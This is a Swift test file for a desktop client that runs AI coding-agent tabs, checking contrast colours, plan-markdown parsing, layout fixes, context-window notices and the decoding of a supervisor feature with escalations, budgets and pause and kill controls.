    runner.test("the contrast formula agrees with known values") {
        runner.expect(abs(ContrastRatio.ratio("000000", "FFFFFF") - 21.0) < 0.01, "black on white is 21:1")
        runner.expect(abs(ContrastRatio.ratio("FFFFFF", "FFFFFF") - 1.0) < 0.001, "identical is 1:1")
        // The audit's measured figure for the old single-value colour on white.
        runner.expect(abs(ContrastRatio.ratio("6BD18F", "FFFFFF") - 1.88) < 0.02, "old added green on white: 1.88")
    }

    runner.test("every light variant reaches 4.5:1 on every light surface it can sit on") {
        for (name, hex) in [("added", GitStatusPalette.addedLight), ("modified", GitStatusPalette.modifiedLight), ("deleted", GitStatusPalette.deletedLight)] {
            for bg in lightSurfaces {
                let r = ContrastRatio.ratio(hex, bg)
                runner.expect(r >= 4.5, "\(name) \(hex) on #\(bg) is \(String(format: "%.2f", r))")
            }
        }
    }

    runner.test("the dark values are exactly what shipped, and the light ones keep their hue") {
        runner.expect(GitStatusPalette.addedDark, equals: "6BD18F", "added dark unchanged")
        runner.expect(GitStatusPalette.modifiedDark, equals: "E8BD78", "modified dark unchanged")
        for bg in darkSurfaces {
            runner.expect(ContrastRatio.ratio(GitStatusPalette.deletedDark, bg) >= 4.5, "deleted dark on #\(bg)")
        }
        for (d, l) in [(GitStatusPalette.addedDark, GitStatusPalette.addedLight), (GitStatusPalette.modifiedDark, GitStatusPalette.modifiedLight), (GitStatusPalette.deletedDark, GitStatusPalette.deletedLight)] {
            runner.expect(abs(ContrastRatio.hue(d) - ContrastRatio.hue(l)) < 4.0, "\(d) -> \(l) stays within 4 degrees of hue")
        }
        runner.expect(ContrastRatio.ratio(GitStatusPalette.addedDark, darkSurfaces[0]) > 8.0, "dark added stays readable")
    }
}

// MARK: - Highlighted row of a filter list (audit W1)

runner.suite("list-selection") {
    runner.test("the first row is highlighted before any arrow key") {
        runner.expect(ListSelection.effective(nil, count: 5), equals: 0, "default to the row Return would run")
        runner.expect(ListSelection.effective(nil, count: 0), equals: nil, "nothing to select")
    }

    runner.test("a stored index follows the list when the filter narrows") {
        runner.expect(ListSelection.effective(9, count: 3), equals: 2, "clamped to the last row")
        runner.expect(ListSelection.effective(-1, count: 3), equals: 0, "clamped to the first row")
    }

    runner.test("arrows start from the highlighted row and stop at the ends") {
        runner.expect(ListSelection.step(nil, by: 1, count: 4), equals: 1, "first arrow-down moves off row 0, not onto it")
        runner.expect(ListSelection.step(3, by: 1, count: 4), equals: 3, "stops at the bottom")
        runner.expect(ListSelection.step(0, by: -1, count: 4), equals: 0, "stops at the top")
        runner.expect(ListSelection.step(2, by: 1, count: 0), equals: nil, "empty list")
    }
}

// MARK: - Reduce Motion (audit S5, W11, K20)

runner.suite("motion-policy") {
    runner.test("movement stops under Reduce Motion; fades and colour changes stay") {
        runner.expect(MotionPolicy.plays(.movement, reduceMotion: true), equals: false, "slides, scales and expansions are dropped")
        runner.expect(MotionPolicy.plays(.movement, reduceMotion: false), equals: true, "normal motion otherwise")
        runner.expect(MotionPolicy.plays(.fade, reduceMotion: true), equals: true, "a crossfade is the sanctioned alternative")
        runner.expect(MotionPolicy.plays(.fade, reduceMotion: false), equals: true, "and plays normally")
    }
}

// MARK: - PlanParser sectioning (ADR-0068 addendum 5 — what is NOT a step)

runner.suite("plan-parser-sections") {
    // Reduced from the plan that surfaced this (2026-09-12): a Scope list that
    // indexes the work, a NUMBERED Definition of Done separated from its
    // heading by a blank line, and the real steps under `## Steps`, written
    // with bold ordinals. It parsed to eleven steps, none of them work.
    let plan = """
    # Plan — Migrate the writer

    ## Scope

    Three open backlog items:
    - [ ] `migrate-the-service-onto-the-writer` (med, chore) — steps 1–3
      - [x] Add writer.rotateToken(...)
      - [ ] pr-review + commit
    - [ ] `pace-the-retry-endpoint` (med, bug) — step 4

    ## Definition of Done

    1. [ ] `RotateTokenEncryptor.java` no longer exists.
    2. [ ] Operator provision writes `rotation_count=1`.
    3. [ ] `make fast` green.

    ## Steps (vertical slices — each verifiable alone)

    **1. Tracer slice — rotate-confirm on the writer.** TDD.
       - Writer: add `rotateToken(...)`.

    **2. Provision on the writer.** TDD.

    **3. Delete `RotateTokenEncryptor` and close the seam.**

    **4. Retry-failed pacing.** TDD.

    ## Advisor caveats — disposition

    - Caveat 1 folded in.
    """

    runner.test("steps come from the named section, not from Scope or the DoD") {
        let steps = PlanParser.steps(from: plan)
        runner.expect(steps.count, equals: 4, "four real steps, not eleven non-steps")
        runner.expect(steps.first?.content.hasPrefix("Tracer slice") == true,
                      "the first step is the first vertical slice, marker and emphasis stripped")
        runner.expect(!steps.contains { $0.content.contains("no longer exists") },
                      "a Definition-of-Done criterion is never a step")
        runner.expect(!steps.contains { $0.content.contains("backlog items") },
                      "a Scope line that indexes the steps is never a step")
        runner.expect(!steps.contains { $0.content.contains("Caveat 1") },
                      "a section after the steps is not swept in")
    }

    runner.test("a blank line does not end a criteria block") {
        let lines = plan.split(separator: "\n", omittingEmptySubsequences: false).map(String.init)
        let criteria = PlanParser.criteriaLineIndexes(of: lines)
        let text = criteria.map { lines[$0] }
        runner.expect(text.contains { $0.contains("no longer exists") },
                      "the numbered criteria under the heading are excluded")
        runner.expect(text.contains { $0.contains("make fast") }, "including the last one")
    }

    runner.test("a numbered criteria block is excluded exactly like a bulleted one") {
        let bulleted = """
        # Plan — X

        ## Definition of Done
        - [ ] the gate denies the write
        - [ ] tests green

        ## Steps
        1. Do the work
        2. Verify it
        """
        runner.expect(PlanParser.steps(from: bulleted).count, equals: 2,
                      "two steps, criteria excluded as before")
    }

    runner.test("a bold ordinal is a step; bold prose is not") {
        runner.expect(PlanParser.stepText(of: "**1. Tracer slice.** TDD.") != nil,
                      "emphasis before a real marker still reads as a step")
        runner.expect(PlanParser.stepText(of: "**A bold sentence about the plan.**") == nil,
                      "emphasis with no marker behind it stays prose")
        runner.expect(PlanParser.stepText(of: "*italic* text") == nil,
                      "a single star with no gap is not a bullet")
    }

    runner.test("a plan that names no step section parses exactly as before") {
        let plain = """
        # Plan — Y

        1. First thing
        2. Second thing
        3. Third thing
        """
        runner.expect(PlanParser.steps(from: plain).count, equals: 3, "unchanged")
    }

    runner.test("a step heading followed by prose falls back to the whole plan") {
        let prose = """
        # Plan — Z

        1. First thing
        2. Second thing

        ## Steps

        Described above; nothing itemised here.
        """
        runner.expect(PlanParser.steps(from: prose).count, equals: 2,
                      "the fallback keeps a named-but-empty section from emptying the plan")
    }

    runner.test("Milestone headings are step groups, not the step section") {
        let grouped = """
        # Plan — W

        ### Milestone A — first
        1. Do A one
        2. Do A two

        ### Milestone B — second
        3. Do B one
        4. Do B two
        """
        runner.expect(PlanParser.steps(from: grouped).count, equals: 4,
                      "all four steps, not just milestone A's two")
    }

    runner.test("a subheading inside the step section does not cut it short") {
        let nested = """
        # Plan — V

        ## Steps

        ### Part one
        1. Do one

        ### Part two
        2. Do two
        """
        runner.expect(PlanParser.steps(from: nested).count, equals: 2,
                      "the section ends at the next same-or-higher heading")
    }

    runner.test("the renderer writes a checkbox onto a bold-ordinal step") {
        var p = Plan(id: "v", title: "V", text: "## Steps\n\n**1. Do the thing.** TDD.", path: nil,
                     steps: [])
        p.steps = PlanParser.steps(from: p.text)
        p.steps[0].status = "completed"
        let rendered = PlanFile.render(p)
        runner.expect(rendered.contains("**1. [x] Do the thing.** TDD."),
                      "emphasis preserved, checkbox inserted after the marker")
    }
}

// MARK: - PlanSpineWatermark (ADR-0116 — the spine and the tail can be ordered)

runner.suite("plan-spine-watermark") {
    runner.test("a replayed batch newer than the server's watermark wins") {
        runner.expect(
            PlanSpineWatermark.replayIsNewer(
                replayAt: "2026-09-11T17:46:37.881Z", spineAt: "2026-09-11T16:44:44.000Z"),
            "the transcript holds progress the sidecar never joined")
    }

    runner.test("a batch the server has already seen does not re-apply") {
        runner.expect(
            !PlanSpineWatermark.replayIsNewer(
                replayAt: "2026-09-11T17:46:37.881Z", spineAt: "2026-09-11T17:46:42.540Z"),
            "turn-end stamp is at or after every event in the turn")
        runner.expect(
            !PlanSpineWatermark.replayIsNewer(
                replayAt: "2026-09-11T17:46:42.540Z", spineAt: "2026-09-11T17:46:42.540Z"),
            "equal is not newer")
    }

    runner.test("an unprojected spine keeps ADR-0052's guarantee") {
        runner.expect(
            !PlanSpineWatermark.replayIsNewer(replayAt: "2026-09-11T17:46:37.881Z", spineAt: nil),
            "no watermark is no evidence — the stored spine stands")
        runner.expect(
            !PlanSpineWatermark.replayIsNewer(replayAt: "2026-09-11T17:46:37.881Z", spineAt: ""),
            "an empty stamp is treated as absent, not as the epoch")
        runner.expect(
            !PlanSpineWatermark.replayIsNewer(replayAt: nil, spineAt: "2026-09-11T16:44:44.000Z"),
            "a tail with no TodoWrite has nothing to layer")
    }
}

// MARK: - context-baseline-notice (ADR-0118)
//
// A fresh tab on a large project started at 71 % of its 200K window and died
// thrashing with nothing on screen to say why. The sidecar now measures every
// turn's fixed load; above half the window the chat shows one quiet row
// naming what fills it. Below that, nothing — the row is a warning, not a meter.

runner.suite("compaction") {
    func says(_ json: String) -> Bool? { Compaction.running(cliEventData: Data(json.utf8)) }
    runner.test("it starts with the program's word and ends with any sign that it is over") {
        runner.expect(says(#"{"type":"system","subtype":"status","status":"compacting"}"#) == true, "it starts")
        runner.expect(says(#"{"type":"system","subtype":"status","status":null,"compact_result":"success"}"#) == false, "it is done")
        runner.expect(says(#"{"type":"system","subtype":"status","status":"requesting"}"#) == false, "the model is asked again")
        runner.expect(says(#"{"type":"system","subtype":"compact_boundary","compact_metadata":{"trigger":"auto","pre_tokens":180000}}"#) == false, "the cut itself")
        runner.expect(says(#"{"type":"assistant","message":{"content":[]}}"#) == false && says(#"{"type":"result","subtype":"success"}"#) == false, "an answer, and the end")
    }
    runner.test("a message about something else changes nothing") {
        runner.expect(says(#"{"type":"system","subtype":"init"}"#) == nil && says(#"{"type":"stream_event"}"#) == nil && says("not json") == nil, "not said")
    }
}

runner.suite("context-baseline-notice") {
    runner.test("no row at or below half the window") {
        let json = #"{"type":"system","subtype":"marvin.context.baseline","totalTokens":100000,"maxTokens":200000,"share":0.5,"used":[{"name":"System prompt","tokens":90000}]}"#
        runner.expect(ContextBaselineNotice.text(cliEventData: Data(json.utf8)) == nil, "50 % is not a warning")
    }

    runner.test("above half: names the load and the two largest parts") {
        let json = #"{"type":"system","subtype":"marvin.context.baseline","totalTokens":142596,"maxTokens":200000,"share":0.71298,"used":[{"name":"System prompt","tokens":93295},{"name":"Messages","tokens":26238},{"name":"Skills","tokens":9934}]}"#
        let text = ContextBaselineNotice.text(cliEventData: Data(json.utf8)) ?? ""
        runner.expect(text.contains("71 %"), "share shown: \(text)")
        runner.expect(text.contains("143K of 200K"), "tokens shown: \(text)")
        runner.expect(text.contains("System prompt 93K"), "largest part named: \(text)")
        runner.expect(text.contains("Messages 26K"), "second part named: \(text)")
        runner.expect(!text.contains("Skills"), "only the two largest: \(text)")
    }

    runner.test("other system events and malformed payloads give no row") {
        runner.expect(ContextBaselineNotice.text(cliEventData: Data(#"{"type":"system","subtype":"init"}"#.utf8)) == nil, "init")
        runner.expect(ContextBaselineNotice.text(cliEventData: Data("not json".utf8)) == nil, "garbage")
    }
}

// MARK: - sidebar-collapse-latch (2026-09-22)
//
// User: "left side pane … is not visible anymore. I can't see any details." —
// rail drawn, every tab blank. The collapse decision is written one run-loop
// turn after the measurement (ADR-0062 addendum 5), and the deferred write
// reused the width captured AT MEASUREMENT. At launch the pane measured 45 pt
// (rail only) and then 471 pt before the write landed: the 471 measurement
// scheduled nothing (state had not changed yet), the stale 45 then collapsed
// the pane, and a width that never changes again never un-collapses it.

runner.suite("sidebar-collapse-latch") {
    runner.test("a full-width measurement arriving before the deferred write wins") {
        let latch = SidebarCollapseLatch()
        runner.expect(latch.record(45, collapsed: false), "narrow schedules a decision")
        runner.expect(!latch.record(471, collapsed: false), "full width needs no change of its own")
        runner.expect(!latch.resolve(collapsed: false), "the deferred write uses 471, so it does not collapse")
    }

    runner.test("a genuine narrow drag still collapses, and widening expands again") {
        let latch = SidebarCollapseLatch()
        runner.expect(latch.record(100, collapsed: false), "drag narrow")
        runner.expect(latch.resolve(collapsed: false), "collapses")
        runner.expect(latch.record(400, collapsed: true), "drag wide")
        runner.expect(!latch.resolve(collapsed: true), "expands")
    }

    runner.test("an unmeasured layout gets no vote") {
        let latch = SidebarCollapseLatch()
        runner.expect(!latch.record(0, collapsed: false), "zero width schedules nothing")
        runner.expect(!latch.resolve(collapsed: false), "and resolves to the current state")
    }
}

// 2026-09-28 — the transcript froze because a prose view answered SwiftUI's
// minimum and maximum width probes with a made-up 400 pt (see TextSizingPolicy).
runner.suite("text-sizing-policy") {
    runner.test("ideal and maximum probes report the natural single-line width") {
        runner.expect(TextSizingPolicy.width(proposal: nil, naturalWidth: 620), equals: 620, "ideal = natural")
        runner.expect(TextSizingPolicy.width(proposal: .infinity, naturalWidth: 620), equals: 620, "max = natural, not 400")
    }

    runner.test("the minimum probe is zero, never wider than a real placement") {
        runner.expect(TextSizingPolicy.width(proposal: 0, naturalWidth: 620), equals: 0, "min = 0, not 400")
        runner.expect(TextSizingPolicy.width(proposal: 0, naturalWidth: 620) <= TextSizingPolicy.width(proposal: 300, naturalWidth: 620),
                      "min never exceeds a real narrow width")
        runner.expect(TextSizingPolicy.measuringWidth(reported: 0, naturalWidth: 620), equals: 620,
                      "a min probe is measured as one line, not typeset at zero width")
    }

    runner.test("a real width is filled, and every answer is consistent across probes") {
        runner.expect(TextSizingPolicy.width(proposal: 1190, naturalWidth: 620), equals: 1190, "fills a real width")
        runner.expect(TextSizingPolicy.width(proposal: 300, naturalWidth: 620), equals: 300, "wraps at a narrow real width")
        let minW = TextSizingPolicy.width(proposal: 0, naturalWidth: 620)
        let maxW = TextSizingPolicy.width(proposal: .infinity, naturalWidth: 620)
        runner.expect(minW <= maxW, "min <= max, so the stack sees a well-formed flexibility range")
    }
}

// 2026-10-01 crash report: "Show full log" set the render window to Int.max,
// then "Show 200 earlier lines" added 200 — arithmetic overflow, SIGTRAP.
runner.suite("history-window") {
    runner.test("widening the full-log window stays at full, never overflows") {
        runner.expect(HistoryWindow.widened(HistoryWindow.full, by: 200), equals: HistoryWindow.full, "full + page = full")
        runner.expect(HistoryWindow.widened(Int.max - 10, by: 200), equals: Int.max, "near the top saturates")
        runner.expect(HistoryWindow.widened(200, by: 200), equals: 400, "an ordinary page adds")
    }
    runner.test("a full window has nothing earlier to page from disk") {
        runner.expect(HistoryWindow.isFull(HistoryWindow.full), "Int.max is the full log")
        runner.expect(!HistoryWindow.isFull(400), "a page window is not")
    }
}

// Agent SDK 0.3.283 / 0.3.286 — warnings and hook feedback arrive as
// `system/informational`, plugin load failures as `system/init.plugin_errors`.
// The chat dropped every system event, so both were invisible.
runner.suite("system-notice") {
    func ev(_ json: String) -> Data { Data(json.utf8) }
    runner.test("informational at notice level and above renders; info does not") {
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"informational","level":"warning","content":"Hook blocked the prompt"}"#)),
                      equals: "⚠ Hook blocked the prompt", "warning is prefixed")
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"informational","level":"notice","content":"Compacted"}"#)),
                      equals: "Compacted", "notice renders plain")
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"informational","level":"info","content":"verbose"}"#)) == nil,
                      "info is transcript-only per the SDK")
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"informational","level":"warning","content":"  "}"#)) == nil,
                      "empty content renders nothing")
    }
    runner.test("plugin load errors on init name the plugin and the reason") {
        let t = SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"init","plugin_errors":[{"plugin":"inline[2]","type":"path-not-found","message":"no such dir","path":"/x/plugins-stage/grafana"},{"plugin":"seo@m","type":"generic-error","message":"bad manifest"}]}"#))
        runner.expect(t, equals: "⚠ 2 plugins did not load — grafana: no such dir; seo@m: bad manifest", "path's last segment names an unnamed entry")
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"init"}"#)) == nil, "a clean init renders nothing")
    }
    runner.test("other events render nothing") {
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"system","subtype":"compact_boundary"}"#)) == nil, "other subtype")
        runner.expect(SystemNotice.text(cliEventData: ev(#"{"type":"assistant"}"#)) == nil, "not system")
    }
}

// MARK: - plan-decision (2026-10-02 — a scope-met handoff is not a question)

runner.suite("plan-decision") {
    runner.test("a scope-met handoff never reads as a pending decision") {
        let done = "**Scope met:** the slice is converted. Anything else, or should I stop?\n\n<!-- marvin:scope-met -->"
        runner.expect(!PlanDecision.isAsking(done), "the marker means the turn is finished")
        runner.expect(!PlanDecision.isAsking("Scope met: done. Anything else, or should I stop?"),
                      "the mandated closing sentence alone is not a question")
    }
    runner.test("a real choice still reads as a decision") {
        runner.expect(PlanDecision.isAsking("Two options: (a) rename, (b) keep. Which option do you want?"),
                      "options plus a question")
        runner.expect(PlanDecision.isAsking("Should I drop the orphan schema, or repair it?"), "a direct ask")
        runner.expect(PlanDecision.isAsking("Done with step 2. Anything else, or should I stop? Also: should I rename the ADR to 0501?"),
                      "a real question next to the closing sentence still counts")
    }
    runner.test("plain text without a question is not a decision") {
        runner.expect(!PlanDecision.isAsking("I recommend option A and will proceed."), "no question mark")
    }
}

runner.suite("server-refusal-text") {
    runner.test("a worktree-failed body reads as the server's own sentence plus the hint") {
        let body = #"{"error":"worktree could not be created: not enough free disk space for a worktree: 2.1 GB free, at least 10.0 GB required","code":"worktree-failed","reason":"x","hint":"Free some disk space and send again, or open a shared-checkout chat instead."}"#
        let text = ServerRefusalText.worktreeFailure(fromBody: body)
        runner.expect(text?.hasPrefix("worktree could not be created: not enough free disk space") == true, "leads with the reason")
        runner.expect(text?.hasSuffix("open a shared-checkout chat instead.") == true, "ends with the way out")
    }
    runner.test("without a hint the error stands alone") {
        runner.expect(ServerRefusalText.worktreeFailure(fromBody: #"{"error":"worktree could not be created: boom","code":"worktree-failed"}"#), equals: "worktree could not be created: boom", "error only")
    }
    runner.test("every other failure is left to the caller") {
        runner.expect(ServerRefusalText.worktreeFailure(fromBody: #"{"error":"busy","code":"worktree-missing"}"#) == nil, "another code")
        runner.expect(ServerRefusalText.worktreeFailure(fromBody: #"{"error":"busy"}"#) == nil, "no code")
        runner.expect(ServerRefusalText.worktreeFailure(fromBody: "not json") == nil, "not JSON")
        runner.expect(ServerRefusalText.worktreeFailure(fromBody: nil) == nil, "no body")
        runner.expect(ServerRefusalText.worktreeFailure(fromBody: #"{"error":"","code":"worktree-failed"}"#) == nil, "empty error")
    }
}

// MARK: - Supervisor (ADR-0127 milestone 6)

private func supStatus(mode: String = "shadow", run: String = "idle", health: String = "ok",
                       autonomy: [String: String] = [:], pause: SupervisorStatus.Pause? = nil,
                       currentWake: SupervisorStatus.Wake? = nil, queued: Int = 0,
                       lastWake: SupervisorStatus.LastWake? = SupervisorStatus.LastWake(at: "2026-10-30T13:58:00Z", outcome: "ok"),
                       watched: Int = 4, open: Int = 0, spent: Double = 3.2, cap: Double = 10,
                       level: String = "ok") -> SupervisorStatus {
    SupervisorStatus(revision: 7, mode: mode, autonomy: autonomy, run: run, pause: pause, currentWake: currentWake,
                     queuedEvents: queued, lastWake: lastWake, health: health, watchedTabs: watched,
                     openEscalations: open,
                     budget: .init(capUsd: cap, spentUsd: spent, resetsAt: "2026-10-31T00:00:00Z", level: level))
}

private let supNow = SessionLedger.parseISO("2026-10-30T14:00:00Z")!
private let supUTC = TimeZone(identifier: "UTC")!

runner.suite("supervisor-wire-decode") {
    runner.test("status envelope decodes the brief §10.1 object") {
        let json = #"{"state":{},"status":{"projectId":"p","revision":3,"mode":"shadow","autonomy":{"questions":"autonomous","nudges":"shadow","posture":"shadow","confirms":"shadow"},"run":"idle","pause":null,"currentWake":null,"queuedEvents":2,"lastWake":{"wakeId":"w1","at":"2026-10-30T13:00:00Z","outcome":"ok"},"health":"ok","healthSince":"x","watchedTabs":4,"openEscalations":1,"budget":{"capUsd":10,"spentUsd":3.2,"spentOwnUsd":1,"spentTabsUsd":2.2,"resetsAt":"2026-10-31T00:00:00Z","level":"ok"},"charter":{"text":"ship","updatedAt":null},"model":{"role":"supervisor","resolved":"claude-sonnet-5-5","label":"Sonnet 5.5"},"stats":{"questions":{"proposals":16,"agreed":15,"agreedBlind":14,"agreementRate":0.94,"humanOnlyProposedAsAct":0,"heuristicMisses":0}},"suggestedBar":{"minProposals":20,"minAgreement":0.9},"confirmsEligible":false,"caps":{"maxActionsPerWake":3}}}"#
        let s = SupervisorStatus.decodeEnvelope(Data(json.utf8))
        runner.expect(s?.revision, equals: 3, "revision")
        runner.expect(s?.autonomousCategories ?? [], equals: ["questions"], "autonomous categories in brief order")
        runner.expect(s?.budget.level, equals: "ok", "budget level")
        runner.expect(s?.stats?["questions"]?.agreementRate, equals: 0.94, "stats")
        runner.expect(s?.personality, equals: nil, "an older sidecar sends no personality")
        let withVoice = json.replacingOccurrences(of: #""confirmsEligible":false"#, with: #""confirmsEligible":false,"personality":"neutral""#)
        runner.expect(SupervisorStatus.decodeEnvelope(Data(withVoice.utf8))?.personality, equals: "neutral", "personality")
        runner.expect(SupervisorStatus.personalities.map(\.id), equals: ["ultron", "marvin", "neutral"], "the picker offers the sidecar's three, Ultron first")
    }
    runner.test("inbox items decode with server actions, raw act and display grounds") {
        let json = #"{"items":[{"id":"i1","revision":2,"createdAt":"2026-10-30T13:59:00Z","wakeId":"w","sessionId":"s1","tabTitle":"fix-flags","ledgerId":"l1","kind":"integration","escalatedBecause":{"code":"human-only","label":"Only you can push","rule":"§4.1 push"},"heuristic":null,"rawAct":{"toolName":"Bash","input":{"command":"git push origin marvin/tab/fix-flags"},"digest":"abc","summary":"git push origin marvin/tab/fix-flags","outward":true,"destructive":false},"preview":null,"question":null,"linkedConfirm":{"sessionId":"s1","turnId":"t","toolUseId":"tu","raisingRule":"supervisor-touched"},"recommendation":{"actionId":"deny","text":"Not in the plan."},"grounds":[{"kind":"plan-step","ref":"plan:[3]","tree":"main","label":"Step 3 keeps it local","provenance":"strong","resolved":true,"excerpt":null,"openTarget":null}],"actions":[{"id":"deny","label":"Deny","role":"refuse","recommended":true,"requiresExpanded":false},{"id":"allow","label":"Allow push","role":"consent","recommended":false,"requiresExpanded":true}],"newTab":null,"postureChange":null,"guardrail":null,"modeAtCreation":"shadow","state":"open","resolvedBy":null,"resolvedAt":null,"burstRank":0}]}"#
        let items = SupervisorInboxItem.decodeList(Data(json.utf8)) ?? []
        runner.expect(items.count, equals: 1, "one item")
        runner.expect(items.first?.rawAct?.outward, equals: true, "outward")
        runner.expect(items.first?.rawAct?.input?.prettyText.contains("git push"), equals: true, "input kept verbatim")
        runner.expect(items.first?.strongGroundCount, equals: 1, "strong grounds")
        runner.expect(items.first?.grounds.first?.citation, equals: "plan [3]", "plan citation")
        runner.expect(items.first?.actions.map(\.label) ?? [], equals: ["Deny", "Allow push"], "server act labels")
    }
    runner.test("a raw stored ground reads unresolved as not resolved and weak") {
        let g = SupervisorGround(kind: "file", ref: "file:src/a.ts:42", provenance: "unresolved")
        runner.expect(g.isResolved, equals: false, "unresolved")
        runner.expect(g.isStrong, equals: false, "not strong")
        runner.expect(g.citation, equals: "src/a.ts:42", "file citation")
    }
    runner.test("ledger page decodes `id` as lineId and keeps seq as identity") {
        let json = #"{"entries":[{"seq":12,"id":"L12","at":"2026-10-30T13:00:00Z","wakeId":null,"actor":"supervisor","sessionId":"s1","tabTitle":"fix-flags","verb":"answer","decision":"propose","mode":"shadow","argDigest":"d","argSummary":"Option B","reason":{"code":"grounded","text":"plan step 3"},"grounds":[],"pairing":{"actualAnswer":["Option B"],"answeredBy":"user","agreement":"agree","proposalSeenBeforeAnswer":false},"inboxItemId":null,"costUsd":null}],"hasMore":true,"nextBefore":12,"todayCount":38}"#
        let page = try? JSONDecoder().decode(SupervisorLedgerPage.self, from: Data(json.utf8))
        runner.expect(page?.entries.first?.id, equals: 12, "seq identity")
        runner.expect(page?.entries.first?.lineId, equals: "L12", "line id")
        runner.expect(page?.todayCount, equals: 38, "today count")
    }
    runner.test("feed events: supervisor.* decode; unknown names do not") {
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.state", data: Data(#"{"projectId":"p","revision":9,"mode":"shadow","paused":false}"#.utf8)), equals: .state(revision: 9, mode: "shadow"), "state")
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.inbox", data: Data(#"{"projectId":"p","change":"resolved","id":"i1","revision":3,"sessionId":"s1","kind":"confirm","state":"resolved","resolvedBy":"tab"}"#.utf8)), equals: .inbox(change: "resolved", id: "i1", sessionId: "s1", state: "resolved", resolvedBy: "tab"), "inbox")
        runner.expect(SupervisorFeedEvent.decode(name: "turn.ended", data: Data("{}".utf8)) == nil, "not ours")
    }
    runner.test("confirm.resolved carries answeredBy through the session feed") {
        let e = SessionFeedEvent.decode(name: "confirm.resolved", data: Data(#"{"marvinSessionId":"s1","projectId":"p","turnId":"t","toolUseId":"q1","decision":"allow","answeredBy":"supervisor","ledgerId":"L1"}"#.utf8))
        runner.expect(e, equals: .confirmResolved(sessionId: "s1", turnId: "t", toolUseId: "q1", answeredBy: "supervisor", decision: "allow"), "answeredBy decoded")
    }
    runner.test("session.posture announces an API-set posture by revision") {
        runner.expect(SessionFeedEvent.decode(name: "session.posture", data: Data(#"{"marvinSessionId":"s1","projectId":"p","postureRevision":4,"postureSource":"user"}"#.utf8)),
                      equals: .posture(sessionId: "s1", revision: 4, source: "user"), "decoded")
    }
    runner.test("the watch row's supervisor and proposal decode; an unknown level reads off") {
        let json = #"{"rows":[{"marvinSessionId":"s1","state":"awaiting-you","pending":[{"turnId":"t","toolUseId":"q1","toolName":"AskUserQuestion","since":"x","userOnly":false,"supervisorProposal":{"ledgerId":"L1","actionId":"answer","grounds":[]},"proposalRevealed":false}],"supervisor":{"delegation":"answer-questions","sharedCheckout":false,"touchedTurn":null,"waitingOnOwn":null,"stoppedByUser":false,"lastActAt":null,"openEscalations":2},"postureRevision":3,"postureSource":"supervisor","posture":{"permissionStrategy":"gated","mode":"plan"}},{"marvinSessionId":"s2","state":"idle","supervisor":{"delegation":"answer-everything"}}]}"#
        let rows = SessionWatchRowWire.decodeSnapshot(Data(json.utf8)) ?? []
        runner.expect(rows.count, equals: 2, "both rows decode")
        runner.expect(rows.first?.supervisor?.delegation, equals: .answerQuestions, "delegation")
        runner.expect(rows.first?.supervisor?.openEscalations, equals: 2, "escalations")
        runner.expect(rows.first?.pending?.first?.supervisorProposal?.ledgerId, equals: "L1", "blind proposal")
        runner.expect(rows.first?.pending?.first?.proposalRevealed, equals: false, "not revealed")
        runner.expect(rows.first?.postureRevision, equals: 3, "posture revision")
        runner.expect(rows.first?.postureSource, equals: "supervisor", "posture source")
        runner.expect(rows.last?.supervisor?.delegation, equals: .off, "unknown level → off")
    }
}

runner.suite("supervisor-strip") {
    runner.test("off, and no status yet") {
        let off = SupervisorStrip.make(status: supStatus(mode: "off"), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(off.state, equals: .off, "off")
        runner.expect(SupervisorStrip.make(status: nil, feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC).state, equals: .off, "no status reads off")
    }
    runner.test("shadow idle: budget first, then watching and last wake") {
        let m = SupervisorStrip.make(status: supStatus(), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(m.state, equals: .shadow, "shadow")
        runner.expect(m.modeLabel, equals: "Shadow", "label")
        runner.expect(m.detail, equals: "$3.20 / $10 · watching 4 · nothing for you · woke 2m ago", "line 2")
        runner.expect(m.showKill, equals: false, "no kill when idle")
        runner.expect(m.primary, equals: .pause, "pause")
        runner.expect(m.meter?.fraction, equals: 0.32, "meter fraction")
        runner.expect(m.meterAccessibilityValue, equals: "32 percent of daily cap", "meter value")
        runner.expect(m.accessibilityValue, equals: "Shadow. Watching 4 tabs. 3 dollars 20 of 10 dollars today. Last woke 2 minutes ago.", "strip value")
    }
    runner.test("a burst names the count on line 1") {
        let m = SupervisorStrip.make(status: supStatus(open: 12), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(m.modeLabel, equals: "Shadow · 12 waiting", "count")
        runner.expect(m.detail, equals: "$3.20 / $10 · watching 4 · woke 2m ago", "line 2 without nothing-for-you")
    }
    runner.test("waking shows Kill; autonomous counts categories") {
        let w = SupervisorStrip.make(status: supStatus(run: "waking", currentWake: .init(wakeId: "w", itemCount: 3)), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(w.state, equals: .waking, "waking")
        runner.expect(w.modeLabel, equals: "Waking · 3 items", "label")
        runner.expect(w.showKill, equals: true, "kill chip")
        let a = SupervisorStrip.make(status: supStatus(mode: "autonomous", autonomy: ["questions": "autonomous", "nudges": "autonomous", "posture": "shadow", "confirms": "shadow"]), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(a.modeLabel, equals: "Autonomous · 2 of 4", "autonomous label")
        runner.expect(a.help, equals: "Autonomous: questions, nudges", "tooltip lists them")
    }
    runner.test("paused by user, killed, breaker") {
        let u = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "user", at: "2026-10-30T14:02:00Z"), queued: 3), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(u.state, equals: .pausedByUser, "user pause")
        runner.expect(u.detail, equals: "paused by you 14:02 · 3 events queued", "detail")
        runner.expect(u.primary, equals: .resume(enabled: true), "resume")
